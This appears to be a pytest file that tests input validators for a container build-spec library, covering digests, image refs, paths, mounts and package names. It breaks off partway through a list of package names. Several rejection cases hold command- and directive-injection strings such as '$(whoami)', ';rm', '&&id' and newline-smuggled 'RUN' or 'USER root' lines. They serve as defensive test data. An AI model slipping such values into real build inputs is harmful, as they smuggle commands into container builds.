"""Behavioural tests for the pure validation helpers used at input boundaries."""

from __future__ import annotations

from collections.abc import Callable
from typing import Any

import pytest

from containerspec.validation import (
    MAX_UID_GID,
    SpecValidationError,
    is_root_user_part,
    require_single_manifest_attestations,
    validate_abs_fs_path,
    validate_artifact_path,
    validate_bind_mount_source,
    validate_bind_mount_target,
    validate_bool,
    validate_build_args,
    validate_build_cache_controls,
    validate_buildx_attestation,
    validate_buildx_cache_spec,
    validate_cache_mount_id,
    validate_comment,
    validate_container_file_path,
    validate_copy_dest,
    validate_directive_value,
    validate_dockerfile_header,
    validate_expandable_path,
    validate_image_ref,
    validate_image_tag,
    validate_image_tags,
    validate_label_key,
    validate_label_mapping,
    validate_mount_target,
    validate_name,
    validate_no_cache_filter,
    validate_npm_version,
    validate_oci_digest,
    validate_oci_media_type,
    validate_octal_mode,
    validate_package,
    validate_parents_copy_src,
    validate_path,
    validate_platform,
    validate_python_find_links,
    validate_python_index_url,
    validate_python_name,
    validate_python_names,
    validate_python_requirement,
    validate_repo_name,
    validate_run_script_shell,
    validate_script,
    validate_secret_mount_id,
    validate_sequence,
    validate_shell_commands,
    validate_stage_name,
    validate_stopsignal,
    validate_str,
    validate_tagged_image_ref,
    validate_tagged_image_refs,
    validate_target_stage,
    validate_tuple,
    validate_user_spec,
    validate_version,
)
from tests.conftest import _sha256_digest, rejected_sequence_shapes

_SHA256_DIGEST = _sha256_digest("ab")
_SHA512_DIGEST = "sha512:" + "cd" * 64
_BLAKE3_DIGEST = "blake3:" + "ef" * 32

_VALID_OCI_DIGESTS = [
    pytest.param(_SHA256_DIGEST, id="sha256"),
    pytest.param("sha256:" + "0123456789abcdef" * 4, id="sha256-mixed-hex"),
    pytest.param(_SHA512_DIGEST, id="sha512"),
    pytest.param(_BLAKE3_DIGEST, id="blake3"),
    pytest.param("sha256+b64:AbCdEf0123_-=", id="extension-plus"),
    pytest.param("sha512.v2:0123456789abcdef==", id="extension-dot"),
    pytest.param("sha384:" + "d" * 96, id="unregistered-hex-algorithm"),
    pytest.param(
        "multihash+base58:QmRZxt2b1FVZPNqd8hsiykDL3TdBDeTSPX9Kv46HmX4Gx8",
        id="extension-multihash",
    ),
]

_INVALID_OCI_DIGESTS = [
    pytest.param(None, id="none"),
    pytest.param("", id="empty"),
    pytest.param("   ", id="whitespace"),
    pytest.param(123, id="int"),
    pytest.param(b"sha256:ab", id="bytes"),
    pytest.param("abc123", id="missing-algorithm"),
    pytest.param("sha256:", id="missing-encoded"),
    pytest.param(":abc123", id="empty-algorithm"),
    pytest.param("SHA256:" + "ab" * 32, id="uppercase-algorithm"),
    pytest.param("sha256:abc 123", id="space-in-encoded"),
    pytest.param("sha256:abc123\n", id="trailing-newline"),
    pytest.param("sha256:abc123\nRUN evil", id="directive-injection"),
    pytest.param("sha256:abc@sha256:def", id="at-sign-in-encoded"),
    pytest.param("sha256:" + "a" * 63, id="sha256-too-short"),
    pytest.param("sha256:" + "a" * 65, id="sha256-too-long"),
    pytest.param("sha512:" + "a" * 127, id="sha512-too-short"),
    pytest.param("sha512:" + "a" * 129, id="sha512-too-long"),
    pytest.param("blake3:" + "a" * 63, id="blake3-too-short"),
    pytest.param("blake3:" + "a" * 65, id="blake3-too-long"),
    pytest.param("sha256:" + "A" * 64, id="sha256-uppercase-hex"),
    pytest.param("sha512:" + "A" * 128, id="sha512-uppercase-hex"),
    pytest.param("blake3:" + "A" * 64, id="blake3-uppercase-hex"),
    pytest.param("sha256:" + "g" * 64, id="sha256-non-hex"),
]

_VALID_IMAGE_REFS = [
    pytest.param("python:3.12-slim", id="tag-only"),
    pytest.param("ghcr.io/acme/tools:1.2", id="registry-tag"),
    pytest.param("localhost:5000/alpine:3.20", id="registry-port"),
    pytest.param(f"python:3.12-slim@{_SHA256_DIGEST}", id="sha256-pinned"),
    pytest.param(f"localhost:5000/alpine:3.20@{_SHA512_DIGEST}", id="sha512-pinned"),
    pytest.param(f"img@{_BLAKE3_DIGEST}", id="blake3-pinned"),
    pytest.param(
        "ghcr.io/acme/tools:1.2@sha256+b64:AbCdEf0123_-=", id="extension-algorithm-pinned"
    ),
]

_SCALAR_VALIDATORS: list[Callable[..., str]] = [
    validate_name,
    validate_stage_name,
    validate_version,
    validate_path,
    validate_expandable_path,
]


@pytest.mark.parametrize("digest", _VALID_OCI_DIGESTS)
def test_accepts_valid_oci_digest_unchanged(digest: str) -> None:
    assert validate_oci_digest(digest) == digest


@pytest.mark.parametrize("digest", _INVALID_OCI_DIGESTS)
def test_rejects_invalid_oci_digest(digest: Any) -> None:
    with pytest.raises(ValueError):
        validate_oci_digest(digest)


@pytest.mark.parametrize(
    ("digest", "algorithm", "length"),
    [
        pytest.param("sha256:" + "a" * 63, "sha256", 64, id="sha256-too-short"),
        pytest.param("sha256:" + "g" * 64, "sha256", 64, id="sha256-non-hex"),
        pytest.param("sha512:" + "A" * 128, "sha512", 128, id="sha512-uppercase-hex"),
        pytest.param("blake3:" + "a" * 65, "blake3", 64, id="blake3-too-long"),
    ],
)
def test_registered_digest_error_names_algorithm_and_length(
    digest: str, algorithm: str, length: int
) -> None:
    with pytest.raises(ValueError) as exc_info:
        validate_oci_digest(digest)

    message = str(exc_info.value)
    assert algorithm in message
    assert str(length) in message
    assert "lowercase hex" in message


def test_oci_digest_error_names_the_field() -> None:
    with pytest.raises(ValueError, match="resolved digest for 'base'"):
        validate_oci_digest("sha256:no", field="resolved digest for 'base'")


_VALID_MEDIA_TYPES = [
    pytest.param("application/vnd.oci.image.manifest.v1+json", id="oci-image-manifest"),
    pytest.param("application/vnd.oci.image.index.v1+json", id="oci-image-index"),
    pytest.param(
        "application/vnd.docker.distribution.manifest.list.v2+json", id="docker-manifest-list"
    ),
    pytest.param("text/plain", id="plain"),
    pytest.param("a/b", id="single-character-sides"),
    pytest.param("Application/VND.OCI.Image.Index.V1+JSON", id="preserved-casing"),
    pytest.param("vendor!name#with$restricted^chars/a.b+c-d_e", id="restricted-characters"),
    pytest.param(f"{'a' * 127}/{'b' * 127}", id="longest-allowed-sides"),
]

_INVALID_MEDIA_TYPES = [
    pytest.param(None, "must be a str", id="none"),
    pytest.param(123, "must be a str", id="int"),
    pytest.param(b"text/plain", "must be a str", id="bytes"),
    pytest.param("", "Invalid", id="empty"),
    pytest.param("   ", "Invalid", id="whitespace"),
    pytest.param("text", "Invalid", id="missing-separator"),
    pytest.param("/plain", "Invalid", id="missing-type"),
    pytest.param("text/", "Invalid", id="missing-subtype"),
    pytest.param("text/plain/extra", "Invalid", id="extra-separator"),
    pytest.param("text/plain; charset=utf-8", "Invalid", id="mime-parameters"),
    pytest.param("text /plain", "Invalid", id="space-in-type"),
    pytest.param("text/pla in", "Invalid", id="space-in-subtype"),
    pytest.param("text/plain\n", "Invalid", id="trailing-newline"),
    pytest.param("text/plain\x00", "Invalid", id="nul-character"),
    pytest.param("téxt/plain", "Invalid", id="non-ascii-type"),
    pytest.param("text/pläin", "Invalid", id="non-ascii-subtype"),
    pytest.param(f"{'a' * 128}/plain", "Invalid", id="type-too-long"),
    pytest.param(f"text/{'b' * 128}", "Invalid", id="subtype-too-long"),
    pytest.param("text/plain(comment)", "Invalid", id="comment-syntax"),
]


@pytest.mark.parametrize("media_type", _VALID_MEDIA_TYPES)
def test_accepts_a_valid_media_type_verbatim(media_type: str) -> None:
    assert validate_oci_media_type(media_type) == media_type


@pytest.mark.parametrize(("media_type", "match"), _INVALID_MEDIA_TYPES)
def test_rejects_an_invalid_media_type(media_type: Any, match: str) -> None:
    with pytest.raises(SpecValidationError, match=match):
        validate_oci_media_type(media_type)


def test_media_type_error_never_echoes_the_value() -> None:
    secret = "registry-token-0123456789/plain; charset=utf-8"

    with pytest.raises(SpecValidationError) as exc_info:
        validate_oci_media_type(secret, field="containerimage.descriptor.mediaType")

    message = str(exc_info.value)
    assert "containerimage.descriptor.mediaType" in message
    assert secret not in message
    assert "registry-token" not in message


@pytest.mark.parametrize("ref", _VALID_IMAGE_REFS)
def test_accepts_valid_image_ref_unchanged(ref: str) -> None:
    assert validate_image_ref(ref, field="base image") == ref


@pytest.mark.parametrize(
    ("ref", "match"),
    [
        pytest.param(None, "must be a str", id="none"),
        pytest.param(123, "must be a str", id="int"),
        pytest.param(b"python:3.12", "must be a str", id="bytes"),
        pytest.param("", "cannot be empty", id="empty"),
        pytest.param("python:3.12\nUSER root", "Invalid base image", id="newline-injection"),
        pytest.param("python:3.12 --platform=linux", "Invalid base image", id="space-injection"),
        pytest.param("python:3.12@", "Invalid base image digest", id="missing-digest"),
        pytest.param("python:3.12@sha256:", "Invalid base image digest", id="missing-encoded"),
        pytest.param("python:3.12@sha256:no", "Invalid base image digest", id="wrong-length"),
        pytest.param(
            "python:3.12@sha256:" + "A" * 64,
            "Invalid base image digest",
            id="uppercase-hex",
        ),
        pytest.param(
            "python:3.12@sha256:" + "a" * 63,
            "Invalid base image digest",
            id="sha256-too-short",
        ),
    ],
)
def test_rejects_invalid_image_ref(ref: Any, match: str) -> None:
    with pytest.raises(ValueError, match=match):
        validate_image_ref(ref, field="base image")


def test_image_ref_digest_error_names_algorithm_and_length() -> None:
    with pytest.raises(ValueError) as exc_info:
        validate_image_ref("python:3.12@sha256:no", field="copy_from_image image")

    message = str(exc_info.value)
    assert "Invalid copy_from_image image digest" in message
    assert "sha256" in message
    assert "64 lowercase hex" in message


@pytest.mark.parametrize(
    "name",
    [
        pytest.param("builder", id="lowercase"),
        pytest.param("Builder", id="preserves-caller-casing"),
        pytest.param("b", id="single-letter"),
        pytest.param("build-stage_1.2", id="allowed-punctuation"),
    ],
)
def test_accepts_buildkit_stage_names_unchanged(name: str) -> None:
    assert validate_stage_name(name) == name


@pytest.mark.parametrize(
    "name",
    [
        pytest.param("1builder", id="leading-digit"),
        pytest.param("_builder", id="leading-underscore"),
        pytest.param("-builder", id="leading-dash"),
        pytest.param("builder/app", id="slash"),
        pytest.param("builder@sha256:abc", id="image-digest"),
        pytest.param("builder user", id="space"),
        pytest.param("büilder", id="non-ascii"),
        pytest.param("builder\nUSER root", id="newline-injection"),
        pytest.param("builder:", id="trailing-colon"),
    ],
)
def test_rejects_names_outside_buildkit_stage_grammar(name: str) -> None:
    with pytest.raises(ValueError, match="Invalid stage name"):
        validate_stage_name(name)


@pytest.mark.parametrize(
    "user",
    [
        pytest.param("root", id="root"),
        pytest.param("0", id="zero"),
        pytest.param("00", id="zero-padded"),
        pytest.param("000", id="zero-padded-long"),
        pytest.param("root:1000", id="root-with-group"),
        pytest.param("0:1000", id="zero-with-group"),
        pytest.param("00:0", id="zero-padded-with-zero-group"),
    ],
)
def test_is_root_user_part_recognizes_root_spellings(user: str) -> None:
    assert is_root_user_part(user) is True


@pytest.mark.parametrize(
    "user",
    [
        pytest.param("app", id="named-user"),
        pytest.param("1000", id="numeric-user"),
        pytest.param("1000:0", id="numeric-user-zero-group"),
        pytest.param("rooted", id="root-prefix"),
    ],
)
def test_is_root_user_part_rejects_non_root_spellings(user: str) -> None:
    assert is_root_user_part(user) is False


@pytest.mark.parametrize(
    "user",
    [
        pytest.param(f"{MAX_UID_GID}", id="uid-at-max"),
        pytest.param(f"0:{MAX_UID_GID}", id="gid-at-max"),
        pytest.param("app:1000", id="named-user-group"),
        pytest.param("0000000000:1", id="padded-zero-uid"),
    ],
)
def test_user_spec_accepts_values_within_uid_gid_bounds(user: str) -> None:
    assert validate_user_spec(user, field="switch_user user") == user


@pytest.mark.parametrize(
    ("user", "field"),
    [
        pytest.param(f"{MAX_UID_GID + 1}", "switch_user user", id="uid-too-large"),
        pytest.param(f"0:{MAX_UID_GID + 1}", "switch_user user group", id="gid-too-large"),
        pytest.param("9" * 5000, "switch_user user", id="uid-beyond-int-parse-limit"),
    ],
)
def test_user_spec_rejects_uid_gid_above_the_linux_maximum(user: str, field: str) -> None:
    with pytest.raises(ValueError, match=rf"{field} must be <= {MAX_UID_GID}"):
        validate_user_spec(user, field="switch_user user")


@pytest.mark.parametrize("validate", _SCALAR_VALIDATORS)
@pytest.mark.parametrize("bad", [None, 123, b"app", ["app"]], ids=["none", "int", "bytes", "list"])
def test_scalar_validators_reject_non_str(validate: Callable[..., str], bad: Any) -> None:
    with pytest.raises(ValueError, match="must be a str"):
        validate(bad, field="field")


@pytest.mark.parametrize("validate", _SCALAR_VALIDATORS)
def test_scalar_validators_reject_empty_value(validate: Callable[..., str]) -> None:
    with pytest.raises(ValueError, match="cannot be empty"):
        validate("", field="field")


@pytest.mark.parametrize("validate", _SCALAR_VALIDATORS)
def test_scalar_validators_return_valid_value(validate: Callable[..., str]) -> None:
    assert validate("app-1", field="field") == "app-1"


@pytest.mark.parametrize(
    "value",
    [
        pytest.param("dist", id="relative"),
        pytest.param("/workspace/apps/$APP/dist", id="plain-reference"),
        pytest.param("/artifacts/${SERVICE}/bin", id="braced-reference"),
        pytest.param("/data/$A", id="single-letter-reference"),
        pytest.param("/data/${APP_1}/bin", id="digits-in-braced-reference"),
        pytest.param("${APP}/dist", id="reference-first"),
        pytest.param("/dist/$APP/", id="trailing-separator"),
        pytest.param("/dist/${APP}*", id="glob-after-reference"),
        pytest.param("/dist/$APP-$SERVICE.bin", id="adjacent-references"),
    ],
)
def test_expandable_path_accepts_literal_and_strict_variable_sources(value: str) -> None:
    assert validate_expandable_path(value, field="copy_from_stage src") == value


@pytest.mark.parametrize(
    "value",
    [
        pytest.param("/dist/${APP:-fallback}", id="default-modifier"),
        pytest.param("/dist/${APP:+set}", id="alternate-modifier"),
        pytest.param("/dist/$(whoami)", id="command-substitution"),
        pytest.param("/dist/`whoami`", id="backtick-substitution"),
        pytest.param("/dist/$", id="lone-dollar"),
        pytest.param("/dist/$1BAD", id="digit-identifier"),
        pytest.param("/dist/${}", id="empty-braced-reference"),
        pytest.param("/dist/${APP", id="unclosed-brace"),
        pytest.param("/dist/${APP}}", id="extra-closing-brace"),
        pytest.param("/dist/$APP}", id="unbalanced-closing-brace"),
        pytest.param("-dist/$APP", id="leading-dash"),
        pytest.param("+dist/$APP", id="leading-plus"),
        pytest.param("/dist/\\$APP", id="backslash"),
        pytest.param('/dist/"$APP"', id="double-quote"),
        pytest.param("/dist/'$APP'", id="single-quote"),
        pytest.param("/dist/$APP extra", id="whitespace"),
        pytest.param("/dist/$APP\nRUN evil", id="newline"),
        pytest.param("/dist/$APP;rm", id="semicolon"),
        pytest.param("/dist/$APP|cat", id="pipe"),
        pytest.param("/dist/$APP&&id", id="ampersand"),
        pytest.param("/dist/païss", id="non-ascii"),
    ],
)
def test_expandable_path_rejects_shell_and_malformed_references(value: str) -> None:
    with pytest.raises(ValueError, match="Invalid copy_from_stage src"):
        validate_expandable_path(value, field="copy_from_stage src")


def test_expandable_path_handles_long_braced_references() -> None:
    name = "A" * 20_000

    assert validate_expandable_path(f"${{{name}}}", field="src") == f"${{{name}}}"
    with pytest.raises(ValueError, match="Invalid src"):
        validate_expandable_path(f"${{{name}", field="src")


@pytest.mark.parametrize(
    "value",
    [
        pytest.param("/dist", id="absolute"),
        pytest.param("dist/*.whl", id="relative-glob"),
        pytest.param("/dist/app?.bin", id="question-glob"),
    ],
)
def test_literal_copy_paths_stay_valid_without_expansion(value: str) -> None:
    assert validate_path(value, field="src") == value
    assert validate_expandable_path(value, field="src") == value


def test_literal_copy_path_still_rejects_a_dollar_reference() -> None:
    with pytest.raises(ValueError, match="Invalid src"):
        validate_path("/dist/$APP", field="src")


@pytest.mark.parametrize(
    "path",
    [
        pytest.param("/home/app", id="conventional-home"),
        pytest.param("/var/lib/app", id="service-directory"),
        pytest.param("/nonexistent", id="non-directory"),
        pytest.param("/usr/sbin/nologin", id="login-shell"),
        pytest.param("/opt/app-1", id="dotted-name"),
    ],
)
def test_abs_fs_path_accepts_absolute_container_paths(path: str) -> None:
    assert validate_abs_fs_path(path, field="user home") == path


@pytest.mark.parametrize(
    "path",
    ["home/app", "./home/app", "../home/app", "app"],
    ids=["relative", "dot-relative", "dotdot-relative", "bare-name"],
)
def test_abs_fs_path_rejects_relative_paths(path: str) -> None:
    with pytest.raises(ValueError, match="Must be an absolute path starting with '/'"):
        validate_abs_fs_path(path, field="user home")


@pytest.mark.parametrize(
    ("value", "match"),
    [
        pytest.param(None, "must be a str", id="none"),
        pytest.param(123, "must be a str", id="int"),
        pytest.param("", "cannot be empty", id="empty"),
        pytest.param("   ", "Invalid user home", id="whitespace"),
        pytest.param("/home/app; id", "Invalid user home", id="semicolon"),
        pytest.param("/home/$app", "Invalid user home", id="variable-expansion"),
        pytest.param("/home/*", "Invalid user home", id="glob"),
        pytest.param("/home/?", "Invalid user home", id="single-char-glob"),
        pytest.param("~app", "Invalid user home", id="tilde"),
        pytest.param("/home/app:1000", "Invalid user home", id="colon"),
        pytest.param("/home/app\nUSER root", "Invalid user home", id="newline-injection"),
        pytest.param("/home/app\n", "Invalid user home", id="trailing-newline"),
    ],
)
def test_abs_fs_path_rejects_unsafe_values(value: object, match: str) -> None:
    with pytest.raises(ValueError, match=match):
        validate_abs_fs_path(value, field="user home")


@pytest.mark.parametrize(
    ("value", "expected"),
    [
        pytest.param("755", "0755", id="three-digits"),
        pytest.param("0755", "0755", id="four-digits"),
        pytest.param("644", "0644", id="file-mode"),
        pytest.param("7777", "7777", id="setuid-setgid-sticky"),
        pytest.param("000", "0000", id="no-permissions"),
    ],
)
def test_octal_mode_canonicalizes_to_four_digits(value: str, expected: str) -> None:
    assert validate_octal_mode(value) == expected


@pytest.mark.parametrize(
    ("value", "match"),
    [
        pytest.param(None, "must be a str", id="none"),
        pytest.param(755, "must be a str", id="int"),
        pytest.param(b"755", "must be a str", id="bytes"),
        pytest.param("", "Invalid mode", id="empty"),
        pytest.param("75", "Invalid mode", id="two-digit-truncation"),
        pytest.param("7", "Invalid mode", id="one-digit-truncation"),
        pytest.param("07555", "Invalid mode", id="five-digits"),
        pytest.param("0888", "Invalid mode", id="non-octal-digits"),
        pytest.param("8", "Invalid mode", id="eight"),
        pytest.param("+755", "Invalid mode", id="plus-sign"),
        pytest.param("-755", "Invalid mode", id="minus-sign"),
        pytest.param(" 755", "Invalid mode", id="leading-space"),
        pytest.param("755 ", "Invalid mode", id="trailing-space"),
        pytest.param("u+x", "Invalid mode", id="symbolic"),
        pytest.param("0755\n", "Invalid mode", id="trailing-newline"),
        pytest.param("\u0660\u0667\u0665\u0665", "Invalid mode", id="non-ascii-digits"),
    ],
)
def test_octal_mode_rejects_invalid_modes(value: object, match: str) -> None:
    with pytest.raises(ValueError, match=match):
        validate_octal_mode(value)


@pytest.mark.parametrize(
    ("value", "expected"),
    [
        pytest.param("/root/.cache/uv", "/root/.cache/uv", id="absolute"),
        pytest.param("/var/cache//apt", "/var/cache/apt", id="repeated-slash"),
        pytest.param("/var/./cache", "/var/cache", id="dot-segment"),
        pytest.param("//run/secrets", "/run/secrets", id="leading-double-slash"),
        pytest.param("/home/app/.cache/go-build", "/home/app/.cache/go-build", id="nested"),
    ],
)
def test_mount_target_normalizes_container_paths(value: str, expected: str) -> None:
    assert validate_mount_target(value) == expected


@pytest.mark.parametrize(
    ("value", "match"),
    [
        pytest.param(None, "must be a str", id="none"),
        pytest.param("var/cache", "Must be an absolute path", id="relative"),
        pytest.param("/", "Must name a directory below '/'", id="root"),
        pytest.param("//", "Must name a directory below '/'", id="double-slash-root"),
        pytest.param("/var/../etc", "Must not contain a '..' segment", id="parent-segment"),
        pytest.param("/var/cache; id", "Invalid mount target", id="semicolon"),
        pytest.param("/var/$CACHE", "Invalid mount target", id="variable-expansion"),
        pytest.param("/var/cache\nRUN id", "Invalid mount target", id="newline-injection"),
    ],
)
def test_mount_target_rejects_unsafe_paths(value: object, match: str) -> None:
    with pytest.raises(ValueError, match=match):
        validate_mount_target(value)


@pytest.mark.parametrize(
    ("value", "expected"),
    [
        pytest.param("/app/package.json", "/app/package.json", id="absolute"),
        pytest.param("package.json", "package.json", id="relative"),
        pytest.param("./package.json", "package.json", id="leading-dot-segment"),
        pytest.param(".hidden", ".hidden", id="dot-file"),
        pytest.param("/app//package.json", "/app/package.json", id="repeated-slash"),
        pytest.param("//app/./package.json", "/app/package.json", id="leading-double-slash"),
        pytest.param("frontend/./package.json", "frontend/package.json", id="inner-dot-segment"),
    ],
)
def test_container_file_path_normalizes_equivalent_spellings(value: str, expected: str) -> None:
    assert validate_container_file_path(value, field="package_json") == expected


@pytest.mark.parametrize(
    ("value", "match"),
    [
        pytest.param(None, "must be a str", id="none"),
        pytest.param("", "cannot be empty", id="empty"),
        pytest.param("/app/", "Must name a file, not a directory", id="trailing-slash"),
        pytest.param(
            "app/package.json/", "Must name a file, not a directory", id="relative-trailing"
        ),
        pytest.param(".", "Must name a file, not '.'", id="current-directory"),
        pytest.param("./.", "Must name a file, not '.'", id="repeated-current-directory"),
        pytest.param("frontend/.", "Must name a file, not '.'", id="relative-trailing-dot"),
        pytest.param("/app/.", "Must name a file, not '.'", id="absolute-trailing-dot"),
        pytest.param("..", "Must not contain a '..' segment", id="parent-directory"),
        pytest.param("../package.json", "Must not contain a '..' segment", id="parent-escape"),
        pytest.param("/app/../package.json", "Must not contain a '..' segment", id="parent-fold"),
        pytest.param("//", "Must name a file, not a directory", id="double-slash-root"),
        pytest.param("/", "Must name a file, not a directory", id="root"),
        pytest.param("package.json\n", "Invalid package_json", id="trailing-newline"),
        pytest.param("-package.json", "Invalid package_json", id="leading-dash"),
        pytest.param("$APP/package.json", "Invalid package_json", id="variable-expansion"),
        pytest.param("package name.json", "Invalid package_json", id="space"),
    ],
)
def test_container_file_path_rejects_paths_that_name_no_file(value: object, match: str) -> None:
    with pytest.raises(SpecValidationError, match=match):
        validate_container_file_path(value, field="package_json")


class TestCopyParentsValidation:
    """``COPY --parents`` keeps relative parents, so a source must name one unambiguously."""

    @pytest.mark.parametrize(
        ("value", "match"),
        [
            pytest.param(
                "/repo/packages/a/pyproject.toml",
                "must be relative for copy parents=True",
                id="absolute",
            ),
            pytest.param(
                "packages/../a/pyproject.toml",
                "must not contain a '..' segment",
                id="parent-segment",
            ),
            pytest.param("a/./b", r"must not contain a '\.' segment", id="internal-dot"),
            pytest.param("a/./", r"must not contain a '\.' segment", id="dot-then-separator"),
            pytest.param("a/.", r"must not contain a '\.' segment", id="trailing-dot"),
            pytest.param("a//./b", r"must not contain a '\.' segment", id="repeated-slash-dot"),
            pytest.param("./a/./b", r"must not contain a '\.' segment", id="relative-then-dot"),
        ],
    )
    def test_rejects_sources_whose_parents_cannot_be_preserved(
        self, value: str, match: str
    ) -> None:
        with pytest.raises(SpecValidationError, match=match):
            validate_parents_copy_src(value)

    @pytest.mark.parametrize(
        "value",
        [
            pytest.param(".", id="dot"),
            pytest.param("./", id="dot-slash"),
            pytest.param("././", id="repeated-dot-slash"),
        ],
    )
    def test_rejects_the_context_root(self, value: str) -> None:
        """The root has no parents to preserve, and BuildKit rejects the copy."""
        with pytest.raises(SpecValidationError, match="is the context root"):
            validate_parents_copy_src(value)

    @pytest.mark.parametrize(
        "value",
        [
            pytest.param("./packages/a/pyproject.toml", id="leading-relative"),
            pytest.param("packages/a/pyproject.toml", id="plain-relative"),
            pytest.param("packages/a/", id="directory"),
            pytest.param("packages//a", id="repeated-separator"),
            pytest.param("packages/*/pyproject.toml", id="explicit-hash-pattern"),
            pytest.param("./-pkg/app.py", id="leading-sign-after-relative-prefix"),
        ],
    )
    def test_accepts_a_relative_source_below_the_context_root(self, value: str) -> None:
        assert validate_parents_copy_src(value) is None


class TestCopyDestValidation:
    @pytest.mark.parametrize("dest", ["/app/", "./", "/"])
    def test_accepts_a_directory_destination(self, dest: str) -> None:
        assert validate_copy_dest(dest, field="copy dest", source_count=1, parents=True) is None

    def test_single_source_without_parents_needs_no_trailing_slash(self) -> None:
        assert validate_copy_dest("/app/pyproject.toml", field="copy dest", source_count=1) is None

    def test_single_parents_source_requires_a_directory_destination(self) -> None:
        """Without the slash, the relative parents silently become a directory name."""
        with pytest.raises(SpecValidationError, match="parents=True requires"):
            validate_copy_dest(
                "/app/pyproject.toml", field="copy dest", source_count=1, parents=True
            )

    def test_multiple_sources_keep_the_multi_source_message(self) -> None:
        with pytest.raises(SpecValidationError, match="2 sources requires"):
            validate_copy_dest("/app", field="copy dest", source_count=2, parents=True)


class TestBindMountPathValidation:
    @pytest.mark.parametrize(
        ("value", "expected"),
        [
            pytest.param("/app", "/app", id="absolute"),
            pytest.param("uv.lock", "uv.lock", id="relative-file"),
            pytest.param(".", ".", id="working-directory"),
            pytest.param("/app//data/./lock", "/app/data/lock", id="normalized-absolute"),
            pytest.param("./config/app.toml", "config/app.toml", id="normalized-relative"),
        ],
    )
    def test_target_accepts_absolute_and_relative_literals(self, value: str, expected: str) -> None:
        assert validate_bind_mount_target(value) == expected

    @pytest.mark.parametrize(
        ("value", "match"),
        [
            pytest.param(None, "must be a str", id="none"),
            pytest.param("", "cannot be empty", id="empty"),
            pytest.param("/", "Must name a path below '/'", id="root"),
            pytest.param("//", "Must name a path below '/'", id="double-slash-root"),
            pytest.param("../app", "Must not contain a '..' segment", id="leading-parent"),
            pytest.param("app/../app", "Must not contain a '..' segment", id="inner-parent"),
            pytest.param("app/*.py", "Invalid bind mount target", id="glob"),
            pytest.param("app/a b", "Invalid bind mount target", id="space"),
            pytest.param("app/a,b", "Invalid bind mount target", id="comma"),
            pytest.param("app/a\\b", "Invalid bind mount target", id="backslash"),
            pytest.param("app/$HOME", "Invalid bind mount target", id="variable"),
            pytest.param("app/a\nb", "Invalid bind mount target", id="newline"),
            pytest.param("app/\ud800", "Invalid bind mount target", id="lone-surrogate"),
        ],
    )
    def test_target_rejects_paths_the_builder_cannot_carry(self, value: object, match: str) -> None:
        with pytest.raises(ValueError, match=match):
            validate_bind_mount_target(value)

    @pytest.mark.parametrize(
        ("value", "expected"),
        [
            pytest.param("/opt/data", "/opt/data", id="absolute"),
            pytest.param("pkg", "pkg", id="relative"),
            pytest.param(".", ".", id="current"),
            pytest.param("/", "/", id="root"),
            pytest.param("./pkg//src", "pkg/src", id="normalized-relative"),
        ],
    )
    def test_source_accepts_relative_and_absolute_spellings(
        self, value: str, expected: str
    ) -> None:
        assert validate_bind_mount_source(value) == expected

    @pytest.mark.parametrize(
        "value",
        [
            pytest.param("../pkg", id="leading-parent"),
            pytest.param("pkg/../pkg", id="inner-parent"),
            pytest.param("pkg/*.py", id="glob"),
            pytest.param("pkg/a b", id="space"),
            pytest.param("pkg/a\nb", id="newline"),
        ],
    )
    def test_source_rejects_parent_segments_and_metacharacters(self, value: str) -> None:
        with pytest.raises(ValueError, match="Invalid bind mount source"):
            validate_bind_mount_source(value)


@pytest.mark.parametrize(
    "value",
    [
        pytest.param("pip-cache", id="simple"),
        pytest.param("team/uv-cache", id="path-shaped"),
        pytest.param("team//uv-cache", id="repeated-slash-preserved"),
        pytest.param("v1.2_cache", id="dots-and-underscore"),
        pytest.param("1", id="leading-digit"),
    ],
)
def test_cache_mount_id_accepts_unambiguous_ids(value: str) -> None:
    assert validate_cache_mount_id(value) == value


@pytest.mark.parametrize(
    ("value", "match"),
    [
        pytest.param(None, "must be a str", id="none"),
        pytest.param("", "cannot be empty", id="empty"),
        pytest.param("/", "not only '/'", id="lone-slash"),
        pytest.param("//", "not only '/'", id="double-slash"),
        pytest.param("pip-cache/", "Must not end with '/'", id="trailing-slash"),
        pytest.param("team/../pip", "Must not contain a '..' segment", id="parent-segment"),
        pytest.param("pip cache", "Invalid cache mount id", id="space"),
        pytest.param("pip;id", "Invalid cache mount id", id="semicolon"),
        pytest.param("pip\ncache", "Invalid cache mount id", id="newline"),
    ],
)
def test_cache_mount_id_rejects_ambiguous_ids(value: object, match: str) -> None:
    with pytest.raises(ValueError, match=match):
        validate_cache_mount_id(value)


@pytest.mark.parametrize(
    "value", [pytest.param("build_token", id="simple"), pytest.param("npmrc-1.2", id="dotted")]
)
def test_secret_mount_id_accepts_flat_identifiers(value: str) -> None:
    assert validate_secret_mount_id(value) == value


@pytest.mark.parametrize(
    "value",
    [
        pytest.param(None, id="none"),
        pytest.param("", id="empty"),
        pytest.param("_token", id="leading-underscore"),
        pytest.param("team/token", id="slash"),
        pytest.param("build token", id="space"),
        pytest.param("token\nid", id="newline"),
    ],
)
def test_secret_mount_id_rejects_non_identifier_values(value: object) -> None:
    with pytest.raises(ValueError):
        validate_secret_mount_id(value)


_VALID_PACKAGE_NAMES = [
    pytest.param("git", id="simple"),
    pytest.param("huggingface_hub[hf_transfer]", id="extras"),
    pytest.param("httpx>=0.27.0", id="pep508-lower-bound"),
    pytest.param("pydantic>=2.0,<3,!=2.5.0", id="pep508-multiple"),
    pytest.param("@types/node", id="npm-scoped"),
    pytest.param("@angular/core@^17.0.0", id="npm-scoped-semver"),
    pytest.param("react@#semver:^18.0.0", id="npm-semver-selector"),
    pytest.param("libc6:amd64=2.36-9+deb12u4", id="debian-arch-version"),
    pytest.param("pkg=1:2.3.4-1", id="epoch-version"),
    pytest.param("github.com/org/tool@v1.0.0", id="go-import-path"),
    pytest.param("user/tap/formula", id="brew-tap"),
    pytest.param("myhttp:foo@bar", id="non-url-colon-prefix"),
    pytest.param("npm:foo@1.0.0", id="npm-alias"),
    pytest.param("alias@npm:@scope/pkg@1.0.0", id="npm-scoped-alias"),
    pytest.param("cmd:git@community", id="colon-prefixed-at-sign"),
    pytest.param("https://repo.example/pkg.deb", id="https-url"),
    pytest.param("https://[2001:db8::1]:8080/pkg.deb", id="https-url-ipv6"),
    pytest.param("https://repo.example/pkg@1.0.deb", id="https-url-at-sign-in-path"),
    pytest.param("file:///opt/pkgs/pkg@1.0.deb", id="file-url"),
    pytest.param("git+https://github.com/org/repo.git@v1.2.3", id="vcs-https-ref"),
